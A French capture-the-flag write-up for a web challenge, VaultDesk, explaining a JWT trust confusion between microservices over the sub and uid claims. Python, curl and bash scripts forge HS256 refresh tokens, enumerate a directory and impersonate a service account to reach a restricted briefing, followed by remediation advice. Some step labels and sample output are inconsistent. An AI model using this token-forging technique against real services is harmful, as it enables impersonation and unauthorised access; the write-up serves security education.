---
title: "ESIG Tech Arena CTF 2026 : VaultDesk"
description: "Confusion de confiance JWT entre microservices sur les claims sub et uid."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | ESIG Tech Arena CTF 2026 |
| **Catégorie** | Web |
| **Équipe** | Chibrax2000 |
| **Cible** | `https://vaultdesk.ctf.esig.tg/` |
| **Flag** | `EthACTF{kid_bound_hmac_meets_uid_trust_split}` |
| **Résolu par** | **Fendi** |

---

## 1. Contexte et Objectif

VaultDesk repose sur une architecture en microservices séparant trois composants majeurs :

- Auth Service
- API Gateway
- Reporting Engine

L'objectif est d'accéder au briefing exécutif sur l'endpoint restreint `/api/reporting/briefings/internal` à partir d'un compte utilisateur standard (`role: user`).

## 2. Analyse de la vulnérabilité (root cause)

La faille vient d'une rupture de confiance inter-services (JWT Trust Confusion) :

- L'API Gateway et l'Auth Service utilisent la claim `sub` pour identifier l'utilisateur authentifié.
- Le Reporting Engine s'appuie sur la claim `uid` pour résoudre l'identité et accorder les autorisations (`role: manager`, `clearance: l2`), sans vérifier si `uid` correspond réellement au sujet authentifié dans `sub`.

En exploitant le mécanisme de Token Exchange avec une signature HMAC (`HS256`) liée à la clé du client API (`kid`), un utilisateur peut forger des tokens pour usurper un compte de service privilégié.

## 3. Déroulement étape par étape

### Étape 1 - Authentification et inspection du JWT

1. Création d'un compte sur la plateforme [https://vaultdesk.ctf.esig.tg/](https://vaultdesk.ctf.esig.tg/) puis connexion.
2. Récupération du token `accessToken` dans DevTools > Application > Local Storage.

Analyse du payload du token utilisateur initial :

- `sub`: Identifiant de l'utilisateur
- `role`: user
- `scope`: reports.basic
- `aud`: vaultdesk-api
- Algorithme : RS256

![Capture d'écran 2026-09-17 133839.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/7e918dbf-541e-4399-b7b4-2f864352c2b0.png)
{: .shadow .rounded-10 }

![Capture d'écran 2026-09-17 134047.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_134047.png)
{: .shadow .rounded-10 }

*Capture 1 : Token utilisateur de base extrait du Local Storage (RS256, role: user, aud: vaultdesk-api).*

### Étape 2 - Identification de l'endpoint cible

La page Reports indique le chemin d'accès au briefing restreint :

- Endpoint : `GET /api/reporting/briefings/internal`
- Requis : `scope = reports.internal`, `audience = vaultdesk-reporting`

Le token utilisateur de base est rejeté par le service en raison d'une audience et d'un scope insuffisants.

JSON

```
HTTP/1.1 403 Forbidden
{
  "error": "Invalid audience or scope",
  "required_scope": "reports.internal",
  "required_audience": "vaultdesk-reporting"
}
```

![Capture d'écran 2026-09-17 134304.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_134304.png)
{: .shadow .rounded-10 }

*la capture 2 montre le rejet de la requête par le Reporting Engine, dû aux claims aud et scope non valides.*

### Étape 3 - Étude de la documentation Developer

La page Developer (Handbook) détaille le fonctionnement de l'API d'authentification :

- `POST /api/auth/refresh`
- `POST /api/auth/token`
- Grant type : `urn:ietf:params:oauth:grant-type:token-exchange`
- Claims requises pour le reporting : `uid`, `clearance: l2`, `aud: vaultdesk-reporting`

![Capture d'écran 2026-09-17 134458.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_134458.png)
{: .shadow .rounded-10 }

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/image_32.png)
{: .shadow .rounded-10 }

*Capture 3 : documente la page Developer, explicitant les endpoints de rafraîchissement et les claims de clearance.*

### Étape 4 - Enregistrement d'un client machine

Dans l'onglet Developer, création d'un client API :

1. Generer le client et conserver le `client_id` et le `client_secret`.
2. Le `client_secret` n'est affiché qu'une seule fois.
3. Le `client_id` servira de référence `kid` dans l'en-tête JWT (`kid: CLIENT_ID`).

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/image_33.png)
{: .shadow .rounded-10 }

*Capture 4 : confirme la création du client machine avec son client_id et son secret.*

### Étape 5 - Fabrication du Refresh Token (HS256)

Pour garantir la précision de la signature HMAC-SHA256 et automatiser la génération des timestamps (`iat` et `exp`), nous utilisons un script Python dédié au lieu d'une interface graphique Web.

Le script prend le `client_id` (servant de `kid` dans l'en-tête), le `client_secret` comme clé de signature, et définit les scopes nécessaires (`token.exchange`, `reports.internal`, `directory.read`).

Crée un fichier `forge.py` :

Python

```python
import jwt
import time

client_id = "37ad5c26-e8b4-4f73-a971-097ec462a7ea"
client_secret = "REDACTED"

headers = {
    "alg": "HS256",
    "typ": "refresh",
    "kid": client_id
}

payload = {
    "sub": "utilisateur9",
    "scope": "token.exchange reports.internal directory.read",
    "typ": "refresh",
    "aud": "vaultdesk-refresh",
    "iss": "https://auth.vaultdesk.local",
    "iat": int(time.time()),
    "exp": int(time.time()) + 3600
}

token = jwt.encode(payload, client_secret, algorithm="HS256", headers=headers)
print("Refresh Token Forge :")
print(token)
```

Exécute le script dans ton terminal :

Bash

```
python3 forge.py
```

![Capture d'écran 2026-09-17 135912.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_135912.png)
{: .shadow .rounded-10 }

*Capture 5 montre la génération locale du Refresh Token signé en HS256 avec la clé secrète du client.*

Et aussi si vous voulez utiliser 

1. Va sur [jwt.io](https://jwt.io/).
2. Change l'algorithme en **HS256**.
3. Dans **HEADER**, colle :

JSON

```
{
  "alg": "HS256",
  "typ": "refresh",
  "kid": "37ad5c26-e8b4-4f73-a971-097ec462a7ea"
}
```

1. Dans **PAYLOAD**, colle :

JSON

```
{
  "sub": "utilisateur9",
  "scope": "token.exchange reports.internal directory.read",
  "typ": "refresh",
  "aud": "vaultdesk-refresh",
  "iss": "https://auth.vaultdesk.local",
  "iat": 1710000000,
  "exp": 1710003600
}
```

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/image_34.png)
{: .shadow .rounded-10 }

Dans **VERIFY SIGNATURE**, coche *secret base64 encoded* (si besoin) et colle ton secret

### Étape 6 - Exécution du Refresh et Token Exchange

1. Envoi du Refresh Token forgé à l'endpoint de rafraîchissement via une requête POST :

Bash

```
curl -X POST https://vaultdesk.ctf.esig.tg/api/auth/refresh \
  -H "Content-Type: application/json" \
  -d '{"refresh_token": "<FORGED_REFRESH_TOKEN>"}'
```

1. Échange du token obtenu contre un token cible :

Bash

```
curl -X POST https://vaultdesk.ctf.esig.tg/api/auth/token \
  -H "Authorization: Bearer <NEW_ACCESS_TOKEN>" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=urn:ietf:params:oauth:grant-type:token-exchange" \
  -d "subject_token=<NEW_ACCESS_TOKEN>" \
  -d "audience=vaultdesk-reporting"
```

Pour exploiter la vulnérabilité de confusion de confiance JWT (`JWT Trust Confusion`) sur l'application VaultDesk, j'ai automatisé la génération du refresh token forgé en injectant le `client_id` dans l'en-tête `kid` et en l'associant au `sub` technique réel de notre utilisateur (`e7375513-309e-496c-89a4-a77d9d314188`).

Le script Python ci-dessous réalise les deux actions critiques :

1. Il forge et envoie le Refresh Token à l'endpoint `/api/auth/refresh` pour obtenir un `access_token` valide.
2. Il réutilise cet `access_token` pour effectuer un échange de jeton (`Token Exchange`) vers l'audience de reporting (`vaultdesk-reporting`).

#### Script d'automatisation complet (`forge.py`) :

Python

```python
import requests
import jwt
import time

real_vd_refresh = "eyJ...REDACTED...REDACTED"

decoded_payload = jwt.decode(real_vd_refresh, options={"verify_signature": False})
my_real_sub = decoded_payload.get("sub")

print(f"[*] Sub extrait avec succès : {my_real_sub}")

client_id = "37ad5c26-e8b4-4f73-a971-097ec462a7ea"
client_secret = "REDACTED"

headers = {"alg": "HS256", "typ": "refresh", "kid": client_id}
payload = {
    "sub": my_real_sub,
    "scope": "token.exchange reports.internal directory.read",
    "typ": "refresh",
    "aud": "vaultdesk-refresh",
    "iss": "https://auth.vaultdesk.local",
    "iat": int(time.time()),
    "exp": int(time.time()) + 3600
}

refresh_token = jwt.encode(payload, client_secret, algorithm="HS256", headers=headers)
if isinstance(refresh_token, bytes):
    refresh_token = refresh_token.decode('utf-8')

r1 = requests.post("https://vaultdesk.ctf.esig.tg/api/auth/refresh", json={"refresh_token": refresh_token})
print("\n--- RESPONSE REFRESH ---")
print("Status:", r1.status_code)
print("Body:", r1.text)

if r1.status_code == 200:
    access_token = r1.json().get("access_token")

    token_url = "https://vaultdesk.ctf.esig.tg/api/auth/token"

    headers_auth = {
        "Authorization": f"Bearer {access_token}",
        "Content-Type": "application/json"
    }

    json_data = {
        "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
        "subject_token": access_token,
        "audience": "vaultdesk-reporting"
    }

    r2 = requests.post(token_url, json=json_data, headers=headers_auth)
    print("\n--- RESPONSE TOKEN EXCHANGE ---")
    print("Status:", r2.status_code)
    print("Body:", r2.text)
```

#### Résultat de l'exécution (`Capture 6`)

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/image_35.png)
{: .shadow .rounded-10 }

*la réponse JSON confirmant la génération de l'access_token lors de la phase de token exchange.*

### Étape 7 - Interrogation de l'annuaire

L'utilisation de l'endpoint `/api/directory` avec le scope `directory.read` permet d'identifier un compte privilégié :

Bash

```bash
#!/bin/bash

TARGET_URL="https://vaultdesk.ctf.esig.tg"
CLIENT_ID="37ad5c26-e8b4-4f73-a971-097ec462a7ea"
CLIENT_SECRET="REDACTED"

SVC_SUB="7c9e6679-7425-40de-944b-e07fc1f90ae7"

echo "[*] Étape 1 : Génération du JWT forgé pour le compte svc-reporter..."

HEADER=$(echo -n '{"alg":"HS256","typ":"refresh","kid":"'$CLIENT_ID'"}' | base64 | tr -d '=' | tr '+' '-' | tr '/' '_')

NOW=$(date +%s)
EXP=$((NOW + 3600))
PAYLOAD=$(echo -n '{"sub":"'$SVC_SUB'","scope":"token.exchange reports.internal directory.read","typ":"refresh","aud":"vaultdesk-refresh","iss":"https://auth.vaultdesk.local","iat":'$NOW',"exp":'$EXP'}' | base64 | tr -d '=' | tr '+' '-' | tr '/' '_')

SIGNATURE=$(echo -n "$HEADER.$PAYLOAD" | openssl dgst -sha256 -hmac "$(echo -n "$CLIENT_SECRET" | xxd -r -p)" -binary | base64 | tr -d '=' | tr '+' '-' | tr '/' '_')

FORGED_REFRESH_TOKEN="$HEADER.$PAYLOAD.$SIGNATURE"
echo "[+] Refresh Token forgé avec succès !"

echo -n "[*] Étape 2 : Envoi de la requête de Refresh..."
REFRESH_RESPONSE=$(curl -s -X POST "$TARGET_URL/api/auth/refresh" \
  -H "Content-Type: application/json" \
  -d "{\"refresh_token\": \"$FORGED_REFRESH_TOKEN\"}")

ACCESS_TOKEN=$(echo "$REFRESH_RESPONSE" | jq -r '.access_token')

if [ "$ACCESS_TOKEN" == "null" ] || [ -z "$ACCESS_TOKEN" ]; then
    echo " [-] Erreur lors du Refresh :"
    echo "$REFRESH_RESPONSE"
    exit 1
fi
echo " [SUCCÈS]"

echo -n "[*] Étape 3 : Interrogation des rapports internes avec le jeton..."
REPORTS_RESPONSE=$(curl -s -X GET "$TARGET_URL/api/reports/internal" \
  -H "Authorization: Bearer $ACCESS_TOKEN")

echo " [TERMINÉ]"
echo -e "\n--- RÉSULTAT DES RAPPORTS INTERNES (FLAG) ---"
echo "$REPORTS_RESPONSE" | jq .
```

- Rends le script exécutable :Bash
    
    ```bash
    chmod +x exploit.sh
    ```
    
- Lance-le :Bash
    
    ```powershell
    ./exploit.sh
    ```
    

Réponse obtenue :

JSON

```json
{
  "workspace": "vaultdesk-prod",
  "identities": [
    {
      "id": "7c9e6679-7425-40de-944b-e07fc1f90ae7",
      "username": "svc-reporter",
      "displayName": "Reporting Automation",
      "role": "manager",
      accountType: "service",
      "notes": "The reporting engine still resolves subject via the uid claim for automation jobs."
    },
    {
      "id": "3fa85f64-5717-4562-b3fc-2c963f66afa6",
      "username": "mchen",
      "displayName": "Maya Chen",
      "role": "analyst",
      "accountType": "human",
      "notes": "Human analyst accounts are not used by the reporting engine."
    }
  ]
}
```

![Capture d'écran 2026-09-17 150924.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_150924.png)
{: .shadow .rounded-10 }

![image.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/image_36.png)
{: .shadow .rounded-10 }

*Énumération de l'annuaire révélant l'identifiant et le rôle manager de svc-reporter.*

### Étape 8 - Exploitation de la confusion UID / SUB

Un nouveau Refresh Token est forgé en combinant :

- `sub`: Identifiant de notre utilisateur (valide pour l'API Gateway)
- `uid`: `7c9e6679-7425-40de-944b-e07fc1f90ae7` (compte `svc-reporter` lu par le Reporting Engine)
- `clearance`: `l2`

on crée un fichier python 

```powershell
nano exploit_final.py
```

Ensuite le code python  avec le compte `svc-reporter`, rafraîchissement, et récupération du rapport/flag :

Python

```python
import requests
import jwt
import time

TARGET_URL = "https://vaultdesk.ctf.esig.tg"
CLIENT_ID = "37ad5c26-e8b4-4f73-a971-097ec462a7ea"
CLIENT_SECRET = "REDACTED"
USER_SUB = "e7375513-309e-496c-89a4-a77d9d314188"
SVC_REPORTER_SUB = "7c9e6679-7425-40de-944b-e07fc1f90ae7"

print("[*] Étape 1 : Génération du JWT forgé (Refresh Token)...")

headers = {
    "alg": "HS256",
    "typ": "refresh",
    "kid": CLIENT_ID
}

now = int(time.time())
payload = {
    "sub": USER_SUB,
    "uid": SVC_REPORTER_SUB,
    "clearance": "l2",  # <-- On injecte le niveau d'habilitation requis !
    "scope": "token.exchange reports.internal directory.read",
    "typ": "refresh",
    "aud": "vaultdesk-refresh",
    "iss": "https://auth.vaultdesk.local",
    "iat": now,
    "exp": now + 3600
}
# Encodage JWT avec le secret client
forged_refresh_token = jwt.encode(payload, CLIENT_SECRET, algorithm="HS256", headers=headers)
if isinstance(forged_refresh_token, bytes):
    forged_refresh_token = forged_refresh_token.decode('utf-8')
print("[+] Refresh Token forgé avec succès !")

print("[*] Étape 2 : Envoi de la requête de Refresh...")
r1 = requests.post(f"{TARGET_URL}/api/auth/refresh", json={"refresh_token": forged_refresh_token})

if r1.status_code != 200:
    print(f" [-] Erreur lors du Refresh (Status {r1.status_code}) :")
    print(r1.text)
    exit(1)

initial_access_token = r1.json().get("access_token")
print(" [SUCCÈS]")

print("[*] Étape 3 : Échange de jeton (Token Exchange vers vaultdesk-reporting avec paramètres complets)...")
exchange_headers = {
    "Authorization": f"Bearer {initial_access_token}",
    "Content-Type": "application/json"
}
exchange_data = {
    "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
    "subject_token": initial_access_token,
    "audience": "vaultdesk-reporting",
    "requested_subject": SVC_REPORTER_SUB,
    "requested_token_type": "urn:ietf:params:oauth:token-type:access_token",
    "scope": "reports.internal directory.read"
}

r2 = requests.post(f"{TARGET_URL}/api/auth/token", json=exchange_data, headers=exchange_headers)

if r2.status_code != 200:
    print(f" [-] Erreur lors du Token Exchange (Status {r2.status_code}) :")
    print(r2.text)
    exit(1)

reporting_token = r2.json().get("access_token")
print(" [SUCCÈS]")

print("[*] Étape 4 : Interrogation du briefing interne avec le token RS256 échangé...")
final_headers = {"Authorization": f"Bearer {reporting_token}"}
r_final = requests.get(f"{TARGET_URL}/api/reporting/briefings/internal", headers=final_headers)

print(" [TERMINÉ]")
print("\n--- RÉSULTAT FINAL (FLAG) ---")
print(f"Status: {r_final.status_code}")
print(r_final.text)

```

Enregistre ce code dans un fichier `exploit_final.py` et lance-le dans ton terminal :

Bash

```
python3 exploit_final.py
```

![Capture d'écran 2026-09-17 155156.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/Capture_dcran_2026-09-17_155156.png)
{: .shadow .rounded-10 }

![Capture d'écran 2026-09-17 155156.png](/assets/img/posts/esig-tech-arena-2026/esig-vaultdesk/bd90ab87-b2e3-4a1d-95bc-6865056149f2.png)
{: .shadow .rounded-10 }

#### *Récupération réussie du briefing exécutif et affichage du flag final.*

`EthACTF{kid_bound_hmac_meets_uid_trust_split}`

## 4. Recommandations de remédiation

1. **Identité unique :** utiliser exclusivement le claim standard `sub` dans l'ensemble des microservices pour résoudre l'identité de l'utilisateur.
2. **Vérification de concordance :** si un claim spécifique comme `uid` est requis, s'assurer qu'il correspond exactement à la valeur de `sub`.
3. **Immuabilité des rôles :** interdire au client d'injecter des privilèges ou des clearances dans les requêtes de rafraîchissement et d'échange de jetons.
4. **Validation stricte inter-services :** appliquer une vérification des paramètres `iss`, `aud`, `typ`, `exp`, `scope`, `kid` et de la signature sur chaque composant de l'architecture.

# Congratulation !

**Challenge résolu avec succès par JSIAS▓**

**Merci de m'avoir lu ! (Спасибо за чтение !)**

---

*Challenge résolu par **Fendi***
